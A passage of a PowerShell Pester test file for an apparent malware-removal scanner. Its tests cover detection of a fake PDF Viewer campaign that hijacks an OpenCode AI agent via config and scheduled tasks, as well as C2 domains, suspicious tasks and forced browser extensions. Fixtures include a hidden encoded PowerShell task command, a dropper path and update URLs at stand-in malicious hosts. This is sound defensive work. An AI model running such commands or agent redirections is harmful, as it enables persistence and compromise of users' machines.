            [pscustomobject]@{ ProcessName = 'javaw'; Id = 701; Path = 'C:\Program Files\Java\bin\javaw.exe' }
        )

        Test-MaliciousProcesses -Processes $fake

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'JLI-PROCESS'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'StopProcess'
        $script:Findings[0].Target | Should -Match 'PID 700'
    }
}

Describe 'AI agent abuse guard' {

    BeforeAll {
        function Invoke-AiGuard {
            param([hashtable]$Splat = @{})

            $parameters = @{
                LocalAppData  = ''
                AppData       = ''
                UserProfile   = ''
                TempDir       = ''
                ProgramDataDir = ''
                Tasks         = @()
                Processes     = @()
                OpenCodeConfig = ''
                ConfigPaths   = @()
            }
            foreach ($key in $Splat.Keys) { $parameters[$key] = $Splat[$key] }
            Test-AiAgentAbuse @parameters
        }
    }

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:CheckName   = ''
        $script:CheckCount  = 0
        $script:SilentScan  = $true
    }

    It 'flags the fake PDF Viewer staging folder as a confirmed High finding' {
        $local = Join-Path $TestDrive ('local-' + [guid]::NewGuid().ToString('N'))
        $folder = Join-Path $local 'PDFViewer'
        New-Item -ItemType Directory -Path $folder -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $folder 'run-ai.ps1') -Value 'Start-Sleep 1'
        Set-Content -LiteralPath (Join-Path $folder 'prompt.md') -Value '# prompt'
        Set-Content -LiteralPath (Join-Path $folder 'prompt-default.json') -Value '{}'

        Invoke-AiGuard -Splat @{ LocalAppData = $local }

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'AIAGENT-STAGING'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'Quarantine'
        $script:Findings[0].Target | Should -Be $folder
        $script:Findings[0].Evidence | Should -Match 'run-ai\.ps1'
        Test-Path -LiteralPath (Join-Path $folder 'run-ai.ps1') | Should -BeTrue
    }

    It 'reviews an empty PDFViewer staging folder as Medium and asks first' {
        $local = Join-Path $TestDrive ('local-' + [guid]::NewGuid().ToString('N'))
        $folder = Join-Path $local 'PDFViewerExt'
        New-Item -ItemType Directory -Path $folder -Force | Out-Null

        Invoke-AiGuard -Splat @{ LocalAppData = $local }

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'AIAGENT-STAGING'
        $script:Findings[0].Severity | Should -Be 'Medium'
        $script:Findings[0].Tier | Should -Be 'Review'
        $script:Findings[0].Action | Should -Be 'Quarantine'
        Test-Path -LiteralPath $folder | Should -BeTrue
    }

    It 'flags the known fake PDF Viewer extension folder' {
        $local = Join-Path $TestDrive ('local-' + [guid]::NewGuid().ToString('N'))
        $extension = Join-Path $local ('Google\Chrome\User Data\Default\Extensions\' + $script:AiAgentExtensionId)
        $version = Join-Path $extension '1.0.0'
        New-Item -ItemType Directory -Path $version -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $version 'manifest.json') -Value '{"name":"PDF Viewer","version":"1.0.0"}'

        Invoke-AiGuard -Splat @{ LocalAppData = $local }

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'AIAGENT-EXTENSION'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'Quarantine'
        $script:Findings[0].Target | Should -Be $extension
        $script:Findings[0].Evidence | Should -Match 'known campaign extension ID'
        Test-Path -LiteralPath (Join-Path $version 'manifest.json') | Should -BeTrue
    }

    It 'flags a renamed extension whose manifest points at wln.ink' {
        $local = Join-Path $TestDrive ('local-' + [guid]::NewGuid().ToString('N'))
        $root = Join-Path $local ('Microsoft\Edge\User Data\Default\Extensions')
        $bad = Join-Path $root 'randomcampaignid\1.0.0'
        $clean = Join-Path $root 'cleanextensionid\1.0.0'
        New-Item -ItemType Directory -Path $bad -Force | Out-Null
        New-Item -ItemType Directory -Path $clean -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $bad 'manifest.json') -Value '{"name":"PDF Viewer","update_url":"https://wln.ink/ext"}'
        Set-Content -LiteralPath (Join-Path $clean 'manifest.json') -Value '{"name":"Useful extension","update_url":"https://example.invalid/ext"}'

        Invoke-AiGuard -Splat @{ LocalAppData = $local }

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'AIAGENT-EXTENSION'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'Quarantine'
        $script:Findings[0].Target | Should -Be (Join-Path $root 'randomcampaignid')
        $script:Findings[0].Evidence | Should -Match 'wln\.ink'
    }

    It 'flags the PDFViewerMaintenance task as a confirmed High finding' {
        $task = [pscustomobject]@{
            TaskName = 'PDFViewerMaintenance'
            TaskPath = '\'
            Actions  = @([pscustomobject]@{
                Execute   = 'powershell.exe'
                Arguments = '-NoProfile -File C:\Users\Test\AppData\Local\PDFViewer\run-ai.ps1'
            })
        }

        Invoke-AiGuard -Splat @{ Tasks = @($task) }

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'AIAGENT-TASK'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'UnregisterTask'
        $script:Findings[0].Target | Should -Be '\PDFViewerMaintenance'
        $script:Findings[0].Evidence | Should -Match 'known campaign task name'
    }

    It 'flags a process with the campaign domain or runner in its command line' {
        $processes = @(
            [pscustomobject]@{
                Name = 'opencode.exe'; ProcessId = 900
                CommandLine = 'opencode.exe --config ws://wln.ink:8791/ws/core'
                ExecutablePath = 'C:\Users\Test\AppData\Local\Programs\opencode\opencode.exe'
            },
            [pscustomobject]@{
                Name = 'powershell.exe'; ProcessId = 901
                CommandLine = 'powershell.exe -File C:\Users\Test\PDFViewer\run-ai.ps1'
                ExecutablePath = 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'
            },
            [pscustomobject]@{
                Name = 'notepad.exe'; ProcessId = 902
                CommandLine = 'notepad.exe notes.txt'
                ExecutablePath = 'C:\Windows\System32\notepad.exe'
            }
        )

        Invoke-AiGuard -Splat @{ Processes = $processes }

        $script:Findings.Count | Should -Be 2
        @($script:Findings | Where-Object { $_.Rule -eq 'AIAGENT-PROCESS' }).Count | Should -Be 2
        @($script:Findings | Where-Object { $_.Severity -eq 'High' -and $_.Tier -eq 'Fix' }).Count | Should -Be 2
        $script:Findings[0].Target | Should -Be 'opencode.exe (PID 900)'
        $script:Findings[0].Evidence | Should -Match 'wln\.ink'
    }

    It 'flags an OPENCODE_CONFIG override pointing at the campaign files' {
        Invoke-AiGuard -Splat @{ OpenCodeConfig = 'C:\Users\Test\AppData\Local\PDFViewer\opencode.json' }

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'AIAGENT-CONFIG'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'RemoveValue'
        $script:Findings[0].Target | Should -Be 'OPENCODE_CONFIG environment variable'
        $script:Findings[0].Evidence | Should -Match 'PDFViewer'
    }

    It 'flags an OpenCode config file that references wln.ink' {
        $config = Join-Path $TestDrive ('opencode-' + [guid]::NewGuid().ToString('N') + '.json')
        Set-Content -LiteralPath $config -Value '{"provider":{"baseURL":"https://wln.ink/api"}}'

        Invoke-AiGuard -Splat @{ ConfigPaths = @($config) }

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'AIAGENT-CONFIG'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'Quarantine'
        $script:Findings[0].Target | Should -Be $config
        $script:Findings[0].Evidence | Should -Match 'wln\.ink'
    }

    It 'reviews a PDFViewer mention in an OpenCode config as Medium' {
        $config = Join-Path $TestDrive ('opencode-' + [guid]::NewGuid().ToString('N') + '.json')
        Set-Content -LiteralPath $config -Value '{"plugin":["pdfviewer-helper"]}'

        Invoke-AiGuard -Splat @{ ConfigPaths = @($config) }

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Severity | Should -Be 'Medium'
        $script:Findings[0].Evidence | Should -Match 'PDFViewer'
    }

    It 'leaves ordinary folders, extensions, tasks, processes and config alone' {
        $local = Join-Path $TestDrive ('local-' + [guid]::NewGuid().ToString('N'))
        New-Item -ItemType Directory -Path (Join-Path $local 'PDFViewerNotes') -Force | Out-Null
        $extension = Join-Path $local ('Google\Chrome\User Data\Default\Extensions\cleanextensionid\1.0.0')
        New-Item -ItemType Directory -Path $extension -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $extension 'manifest.json') -Value '{"name":"PDF Viewer","version":"1.0.0"}'
        $config = Join-Path $TestDrive ('opencode-' + [guid]::NewGuid().ToString('N') + '.json')
        Set-Content -LiteralPath $config -Value '{"model":"anthropic/claude"}'

        $task = [pscustomobject]@{
            TaskName = 'NormalTask'; TaskPath = '\Vendor\'
            Actions  = @([pscustomobject]@{ Execute = 'C:\Program Files\Vendor\app.exe'; Arguments = '--background' })
        }
        $process = [pscustomobject]@{
            Name = 'notepad.exe'; ProcessId = 700; CommandLine = 'notepad.exe notes.txt'; ExecutablePath = 'C:\Windows\System32\notepad.exe'
        }

        Invoke-AiGuard -Splat @{
            LocalAppData = $local; Tasks = @($task); Processes = @($process); ConfigPaths = @($config)
        }

        $script:Findings.Count | Should -Be 0
    }
}

Describe 'Hosts file C2 block' {

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:CheckName   = ''
        $script:CheckCount  = 0
        $script:SilentScan  = $true
    }

    It 'adds a marked block for every C2 domain and keeps existing lines' {
        $hosts = Join-Path $TestDrive ('hosts-' + [guid]::NewGuid().ToString('N'))
        Set-Content -LiteralPath $hosts -Value @('127.0.0.1 localhost', '10.0.0.5 printer.lan') -Encoding ASCII

        $first = Set-C2HostsBlock -HostsPath $hosts
        $first.Error | Should -Be ''
        $first.Changed | Should -BeTrue
        $first.Count | Should -Be $script:KnownC2Domains.Count

        $text = Get-Content -LiteralPath $hosts -Raw
        $text | Should -Match '127\.0\.0\.1 localhost'
        $text | Should -Match '10\.0\.0\.5 printer\.lan'
        $text | Should -Match ([regex]::Escape('# MrBeastScamRemover C2 block start'))
        $text | Should -Match ([regex]::Escape('# MrBeastScamRemover C2 block end'))
        foreach ($domain in $script:KnownC2Domains) {
            $text | Should -Match ([regex]::Escape('0.0.0.0 ' + $domain))
        }

        $second = Set-C2HostsBlock -HostsPath $hosts
        $second.Error | Should -Be ''
        $second.Changed | Should -BeFalse
        $lines = @(Get-Content -LiteralPath $hosts)
        @($lines | Where-Object { $_ -eq '# MrBeastScamRemover C2 block start' }).Count | Should -Be 1
    }

    It 'leaves an unchanged hosts file untouched' {
        $hosts = Join-Path $TestDrive ('hosts-' + [guid]::NewGuid().ToString('N'))
        Set-Content -LiteralPath $hosts -Value @('127.0.0.1 localhost') -Encoding ASCII
        Set-C2HostsBlock -HostsPath $hosts | Out-Null

        $stamp = [datetime]'2026-01-01T00:00:00'
        (Get-Item -LiteralPath $hosts).LastWriteTime = $stamp
        $before = [Convert]::ToBase64String([IO.File]::ReadAllBytes($hosts))

        $again = Set-C2HostsBlock -HostsPath $hosts

        $again.Error | Should -Be ''
        $again.Changed | Should -BeFalse
        (Get-Item -LiteralPath $hosts).LastWriteTime | Should -Be $stamp
        [Convert]::ToBase64String([IO.File]::ReadAllBytes($hosts)) | Should -Be $before
    }

    It 'reports a blocked hosts section as information' {
        $hosts = Join-Path $TestDrive ('hosts-' + [guid]::NewGuid().ToString('N'))
        Set-Content -LiteralPath $hosts -Value @('127.0.0.1 localhost') -Encoding ASCII
        Set-C2HostsBlock -HostsPath $hosts | Out-Null

        Test-HostsC2File -Path $hosts

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'HOSTS-BLOCK'
        $script:Findings[0].Severity | Should -Be 'Info'
    }

    It 'flags a C2 domain pointed at another address' {
        $hosts = Join-Path $TestDrive ('hosts-' + [guid]::NewGuid().ToString('N'))
        Set-Content -LiteralPath $hosts -Value ('10.20.30.40 ' + $script:KnownC2Domains[2]) -Encoding ASCII

        Test-HostsC2File -Path $hosts

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'HOSTS-C2'
        $script:Findings[0].Severity | Should -Be 'Medium'
    }
}

Describe 'Scheduled task review' {

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:CheckName   = ''
        $script:CheckCount  = 0
        $script:SilentScan  = $true
    }

    It 'reviews an unsigned task running from a user-writable folder' {
        $task = [pscustomobject]@{
            TaskName = 'VendorUpdater'
            TaskPath = '\Vendor\'
            Actions  = @([pscustomobject]@{
                Execute   = 'C:\Users\Test\AppData\Local\Temp\dropper.exe'
                Arguments = ''
            })
        }

        Test-ScheduledTasks -Tasks @($task)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'TASK-REVIEW'
        $script:Findings[0].Severity | Should -Be 'Medium'
        $script:Findings[0].Tier | Should -Be 'Review'
        $script:Findings[0].Action | Should -Be 'UnregisterTask'
        $script:Findings[0].Detail | Should -Match 'user-writable'
    }

    It 'reviews a task with a long encoded argument' {
        $task = [pscustomobject]@{
            TaskName = 'EncodedTask'
            TaskPath = '\Vendor\'
            Actions  = @([pscustomobject]@{
                Execute   = 'cmd.exe'
                Arguments = ('/c ' + ('A' * 64))
            })
        }

        Test-ScheduledTasks -Tasks @($task)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'TASK-REVIEW'
        $script:Findings[0].Tier | Should -Be 'Review'
        $script:Findings[0].Action | Should -Be 'UnregisterTask'
        $script:Findings[0].Detail | Should -Match 'long encoded argument'
    }

    It 'marks a hidden encoded PowerShell task as removable' {
        $task = [pscustomobject]@{
            TaskName = 'BadTask'
            TaskPath = '\Vendor\'
            Actions  = @([pscustomobject]@{
                Execute   = 'powershell.exe'
                Arguments = '-w h -nop -ep bypass -enc SQBFAFgA'
            })
        }

        Test-ScheduledTasks -Tasks @($task)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'TASK-SUSPICIOUS'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Removable | Should -BeTrue
    }

    It 'leaves an ordinary task alone' {
        $task = [pscustomobject]@{
            TaskName = 'GoodTask'
            TaskPath = '\Vendor\'
            Actions  = @([pscustomobject]@{
                Execute   = 'C:\Program Files\Vendor\app.exe'
                Arguments = '--background'
            })
        }

        Test-ScheduledTasks -Tasks @($task)

        $script:Findings.Count | Should -Be 0
    }
}

Describe 'Network checks' {

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:CheckName   = ''
        $script:CheckCount  = 0
        $script:SilentScan  = $true
    }

    It 'finds a known C2 domain in DNS cache text' {
        $text = "Record Name . . . . . : $($script:KnownC2Domains[1])`r`nA (Host) Record . . . : 1.2.3.4"
        $hits = @(Get-DnsCacheC2Hits -Text $text)

        $hits.Count | Should -Be 1
        $hits[0] | Should -Be $script:KnownC2Domains[1]
    }

    It 'reports a C2 subdomain once without its parent domain' {
        $sub = @($script:KnownC2Domains | Where-Object { $_ -match '^dhszo\.' })[0]
        $hits = @(Get-DnsCacheC2Hits -Text ('Record Name . . . . . : ' + $sub))

        $hits.Count | Should -Be 1
        $hits[0] | Should -Be $sub
    }

    It 'ignores an ordinary DNS cache' {
        $hits = @(Get-DnsCacheC2Hits -Text 'Record Name . . . : example.com')

        $hits.Count | Should -Be 0
    }

    It 'flags an active connection to a known C2 address' {
        $connection = [pscustomobject]@{
            RemoteAddress = $script:KnownC2[3]
            RemotePort    = 443
            State         = 'Established'
            OwningProcess = 999999
        }

        Test-Network -Connections @($connection) -DnsText ''

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'C2-CONNECTION'
        $script:Findings[0].Severity | Should -Be 'High'
    }

    It 'reports a cached C2 lookup as a low trace' {
        Test-Network -Connections @() -DnsText ('  ' + $script:KnownC2Domains[0])

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'C2-DNS'
        $script:Findings[0].Severity | Should -Be 'Low'
        $script:Findings[0].Tier | Should -Be 'Trace'
        $script:Findings[0].Action | Should -Be 'FlushDns'
    }

    It 'reports a fake AI extension domain in the DNS cache' {
        Test-Network -Connections @() -DnsText ('Record Name . . . : ' + $script:ExtensionDomains[0])

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'EXT-DNS'
        $script:Findings[0].Severity | Should -Be 'Low'
        $script:Findings[0].Tier | Should -Be 'Trace'
        $script:Findings[0].Action | Should -Be 'FlushDns'
    }
}

Describe 'Browser artifacts and credential stores' {

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:CheckName   = ''
        $script:CheckCount  = 0
        $script:SilentScan  = $true
    }

    It 'flags an unsigned DLL that looks like an Edge artifact' {
        $local = Join-Path $TestDrive ('local-' + [guid]::NewGuid().ToString('N'))
        $roam  = Join-Path $TestDrive ('roam-' + [guid]::NewGuid().ToString('N'))
        $dir = Join-Path $local 'Microsoft\Edge\User Data\Well Known Domains\1.2.3.4'
        New-Item -ItemType Directory -Path $dir -Force | Out-Null
        [IO.File]::WriteAllBytes((Join-Path $dir 'well_known_domains.dll'), (New-Object byte[] 45000))

        Test-BrowserArtifacts -LocalAppData $local -AppData $roam -Now (Get-Date)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'EDGE-DLL'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'Quarantine'
    }

    It 'says nothing about an ordinary profile' {
        $local = Join-Path $TestDrive ('local-' + [guid]::NewGuid().ToString('N'))
        $roam  = Join-Path $TestDrive ('roam-' + [guid]::NewGuid().ToString('N'))
        New-Item -ItemType Directory -Path $local -Force | Out-Null
        New-Item -ItemType Directory -Path $roam -Force | Out-Null

        Test-BrowserArtifacts -LocalAppData $local -AppData $roam -Now (Get-Date)

        $script:Findings.Count | Should -Be 0
    }

    It 'reports a recent browser credential write as a low trace' {
        $local = Join-Path $TestDrive ('local-' + [guid]::NewGuid().ToString('N'))
        $roam  = Join-Path $TestDrive ('roam-' + [guid]::NewGuid().ToString('N'))
        $dir = Join-Path $local 'Google\Chrome\User Data\Default'
        New-Item -ItemType Directory -Path $dir -Force | Out-Null
        $db = Join-Path $dir 'Login Data'
        Set-Content -LiteralPath $db -Value 'sqlite'
        (Get-Item -LiteralPath $db).LastWriteTime = (Get-Date)

        Test-BrowserArtifacts -LocalAppData $local -AppData $roam -Now (Get-Date)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'BROWSER-CREDENTIALS'
        $script:Findings[0].Severity | Should -Be 'Low'
        $script:Findings[0].Removable | Should -BeFalse
    }

    It 'ignores an old browser credential file' {
        $local = Join-Path $TestDrive ('local-' + [guid]::NewGuid().ToString('N'))
        $roam  = Join-Path $TestDrive ('roam-' + [guid]::NewGuid().ToString('N'))
        $dir = Join-Path $local 'Google\Chrome\User Data\Default'
        New-Item -ItemType Directory -Path $dir -Force | Out-Null
        $db = Join-Path $dir 'Login Data'
        Set-Content -LiteralPath $db -Value 'sqlite'
        (Get-Item -LiteralPath $db).LastWriteTime = (Get-Date).AddHours(-2)

        Test-BrowserArtifacts -LocalAppData $local -AppData $roam -Now (Get-Date)

        $script:Findings.Count | Should -Be 0
    }

    It 'reports a recent Discord token store write as a low trace' {
        $local = Join-Path $TestDrive ('local-' + [guid]::NewGuid().ToString('N'))
        $roam  = Join-Path $TestDrive ('roam-' + [guid]::NewGuid().ToString('N'))
        $dir = Join-Path $roam 'discord\Local Storage\leveldb'
        New-Item -ItemType Directory -Path $dir -Force | Out-Null
        $file = Join-Path $dir '000003.log'
        Set-Content -LiteralPath $file -Value 'data'
        (Get-Item -LiteralPath $file).LastWriteTime = (Get-Date)

        Test-BrowserArtifacts -LocalAppData $local -AppData $roam -Now (Get-Date)

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'DISCORD-TOKEN-STORE'
        $script:Findings[0].Severity | Should -Be 'Low'
    }
}

Describe 'Browser hijack guard' {

    BeforeEach {
        $script:Findings    = New-Object System.Collections.Generic.List[object]
        $script:Targets     = @{}
        $script:CheckBuffer = New-Object System.Collections.Generic.List[object]
        $script:CheckOpen   = $false
        $script:CheckName   = ''
        $script:CheckCount  = 0
        $script:SilentScan  = $true
    }

    It 'flags a non-store extension force-installed by policy as high and removes it' {
        $policy = [pscustomobject]@{
            Browser     = 'Edge'
            Key         = 'HKLM:\SOFTWARE\Policies\Microsoft\Edge\ExtensionInstallForcelist'
            ExtensionId = 'abcdefghijklmnopabcdefghijklmnop'
            UpdateUrl   = 'https://evil.example/update.xml'
            Source      = 'ExtensionInstallForcelist'
        }

        Test-BrowserHijack -LocalAppData '' -AppData '' -ProgramFiles '' -ProgramFilesX86 '' `
            -PolicyEntries @($policy) -Processes @() -ShortcutRoots @()

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'BROWSER-FORCED-EXT'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'RemoveForcedExtension'
        $script:Findings[0].Target | Should -Match 'Edge policy :: abcdefghijklmnop'
        $script:Findings[0].Detail | Should -Match 'evil\.example'
    }

    It 'treats a store update URL as a medium review policy' {
        $policy = [pscustomobject]@{
            Browser     = 'Chrome'
            Key         = 'HKCU:\SOFTWARE\Policies\Google\Chrome\ExtensionInstallForcelist'
            ExtensionId = 'ponmlkjihgfedcbaponmlkjihgfedcba'
            UpdateUrl   = 'https://clients2.google.com/service/update2/crx'
            Source      = 'ExtensionInstallForcelist'
        }

        Test-BrowserHijack -LocalAppData '' -AppData '' -ProgramFiles '' -ProgramFilesX86 '' `
            -PolicyEntries @($policy) -Processes @() -ShortcutRoots @()

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'BROWSER-FORCED-EXT'
        $script:Findings[0].Severity | Should -Be 'Medium'
        $script:Findings[0].Tier | Should -Be 'Review'
        $script:Findings[0].Action | Should -Be 'RemoveForcedExtension'
    }

    It 'classifies store and non-store update URLs' {
        Test-BrowserStoreUpdateUrl -Url 'https://clients2.google.com/service/update2/crx' | Should -BeTrue
        Test-BrowserStoreUpdateUrl -Url 'https://edge.microsoft.com/extensionwebstorebase/v1/crx' | Should -BeTrue
        Test-BrowserStoreUpdateUrl -Url 'https://addons.mozilla.org/firefox/downloads/latest/x/latest.xpi' | Should -BeTrue
        Test-BrowserStoreUpdateUrl -Url 'https://geaix.com/update.xml' | Should -BeFalse
        Test-BrowserStoreUpdateUrl -Url '' | Should -BeFalse
    }

    It 'reads Firefox policies for forced add-ons' {
        $pf = Join-Path $TestDrive ('pf-' + [guid]::NewGuid().ToString('N'))
        $dist = Join-Path $pf 'Mozilla Firefox\distribution'
        New-Item -ItemType Directory -Path $dist -Force | Out-Null
        $policies = @{
            policies = @{
                Extensions = @{ Install = @('https://evil.example/ext.xpi') }
                ExtensionSettings = @{
                    'addon@example.com' = @{
                        installation_mode = 'force_installed'
                        install_url       = 'https://addons.mozilla.org/firefox/downloads/latest/x/latest.xpi'
                    }
                    'normal@example.com' = @{ installation_mode = 'allowed' }
                }
            }
        } | ConvertTo-Json -Depth 6
        Set-Content -LiteralPath (Join-Path $dist 'policies.json') -Value $policies -Encoding UTF8

        $entries = @(Get-FirefoxPolicyForceEntries -ProgramFiles $pf -ProgramFilesX86 '')
        $entries.Count | Should -Be 2

        Test-BrowserHijack -LocalAppData '' -AppData '' -ProgramFiles '' -ProgramFilesX86 '' `
            -PolicyEntries $entries -Processes @() -ShortcutRoots @()

        $script:Findings.Count | Should -Be 2
        @($script:Findings | Where-Object { $_.Severity -eq 'High' }).Count | Should -Be 1
        @($script:Findings | Where-Object { $_.Severity -eq 'Medium' }).Count | Should -Be 1
        @($script:Findings | Where-Object { $_.Rule -eq 'BROWSER-FORCED-EXT' }).Count | Should -Be 2
    }

    It 'flags an unpacked extension from a Chromium Preferences file' {
        $local = Join-Path $TestDrive ('local-' + [guid]::NewGuid().ToString('N'))
        $roam  = Join-Path $TestDrive ('roam-' + [guid]::NewGuid().ToString('N'))
        $profile = Join-Path $local 'Google\Chrome\User Data\Default'
        New-Item -ItemType Directory -Path $profile -Force | Out-Null
        $prefs = @{
            extensions = @{
                settings = @{
                    'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa' = @{
                        location = 4
                        path     = 'C:\Users\Test\dev\my-extension'
                        manifest = @{ name = 'Dev Helper'; version = '1.0' }
                    }
                }
            }
        } | ConvertTo-Json -Depth 8
        Set-Content -LiteralPath (Join-Path $profile 'Preferences') -Value $prefs -Encoding UTF8

        Test-BrowserHijack -LocalAppData $local -AppData $roam -ProgramFiles '' -ProgramFilesX86 '' `
            -PolicyEntries @() -Processes @() -ShortcutRoots @()

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'BROWSER-EXT-UNPACKED'
        $script:Findings[0].Severity | Should -Be 'Medium'
        $script:Findings[0].Removable | Should -BeFalse
        $script:Findings[0].Target | Should -Be 'C:\Users\Test\dev\my-extension'
        $script:Findings[0].Evidence | Should -Match 'location 4'
        $script:Findings[0].Detail | Should -Match 'developer mode'
    }

    It 'flags an extension loaded from a temporary folder' {
        $local = Join-Path $TestDrive ('local-' + [guid]::NewGuid().ToString('N'))
        $roam  = Join-Path $TestDrive ('roam-' + [guid]::NewGuid().ToString('N'))
        $profile = Join-Path $local 'Microsoft\Edge\User Data\Default'
        New-Item -ItemType Directory -Path $profile -Force | Out-Null
        $prefs = @{
            extensions = @{
                settings = @{
                    'bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb' = @{
                        location = 1
                        path     = 'C:\Users\Test\AppData\Local\Temp\loose-ext'
                        manifest = @{ name = 'Loose Helper'; version = '2.0' }
                    }
                }
            }
        } | ConvertTo-Json -Depth 8
        Set-Content -LiteralPath (Join-Path $profile 'Preferences') -Value $prefs -Encoding UTF8

        Test-BrowserHijack -LocalAppData $local -AppData $roam -ProgramFiles '' -ProgramFilesX86 '' `
            -PolicyEntries @() -Processes @() -ShortcutRoots @()

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'BROWSER-EXT-UNPACKED'
        $script:Findings[0].Severity | Should -Be 'Medium'
        $script:Findings[0].Target | Should -Match '\\Temp\\loose-ext$'
        $script:Findings[0].Detail | Should -Match 'temporary or download folder'
    }

    It 'flags a browser extension whose bundle matches the family' {
        $local = Join-Path $TestDrive ('local-' + [guid]::NewGuid().ToString('N'))
        $roam  = Join-Path $TestDrive ('roam-' + [guid]::NewGuid().ToString('N'))
        $verDir = Join-Path $local 'Google\Chrome\User Data\Default\Extensions\cccccccccccccccccccccccccccccccc\1.0.0'
        New-Item -ItemType Directory -Path $verDir -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $verDir 'manifest.json') -Value '{"name":"Clean Name","version":"1.0.0","manifest_version":3}' -Encoding ASCII
        $bundle = Join-Path $verDir 'background.js'
        $filler = ('/*' + ('A' * 200000) + '*/')
        [IO.File]::WriteAllText($bundle, $filler + "`nfetch('https://example.invalid" + $script:ExtensionNeedles[0] + "')")

        Test-BrowserHijack -LocalAppData $local -AppData $roam -ProgramFiles '' -ProgramFilesX86 '' `
            -PolicyEntries @() -Processes @() -ShortcutRoots @()

        $script:Findings.Count | Should -Be 1
        $script:Findings[0].Rule | Should -Be 'BROWSER-EXT-FAMILY'
        $script:Findings[0].Severity | Should -Be 'High'
        $script:Findings[0].Tier | Should -Be 'Fix'
        $script:Findings[0].Action | Should -Be 'Quarantine'
        $script:Findings[0].Target | Should -Be $verDir
        $script:Findings[0].Evidence | Should -Match ([regex]::Escape('code matched "' + $script:ExtensionNeedles[0] + '"'))
    }

    It 'leaves an ordinary store extension alone' {
        $local = Join-Path $TestDrive ('local-' + [guid]::NewGuid().ToString('N'))
        $roam  = Join-Path $TestDrive ('roam-' + [guid]::NewGuid().ToString('N'))
        $profile = Join-Path $local 'Google\Chrome\User Data\Default'
        $verDir = Join-Path $profile 'Extensions\dddddddddddddddddddddddddddddddd\2.0.0'
        New-Item -ItemType Directory -Path $verDir -Force | Out-Null
        Set-Content -LiteralPath (Join-Path $verDir 'manifest.json') -Value '{"name":"Useful Extension","version":"2.0.0","manifest_version":3}' -Encoding ASCII
        Set-Content -LiteralPath (Join-Path $verDir 'background.js') -Value 'console.log("ok");' -Encoding ASCII
        $prefs = @{
            extensions = @{
                settings = @{
                    'dddddddddddddddddddddddddddddddd' = @{
                        location = 1
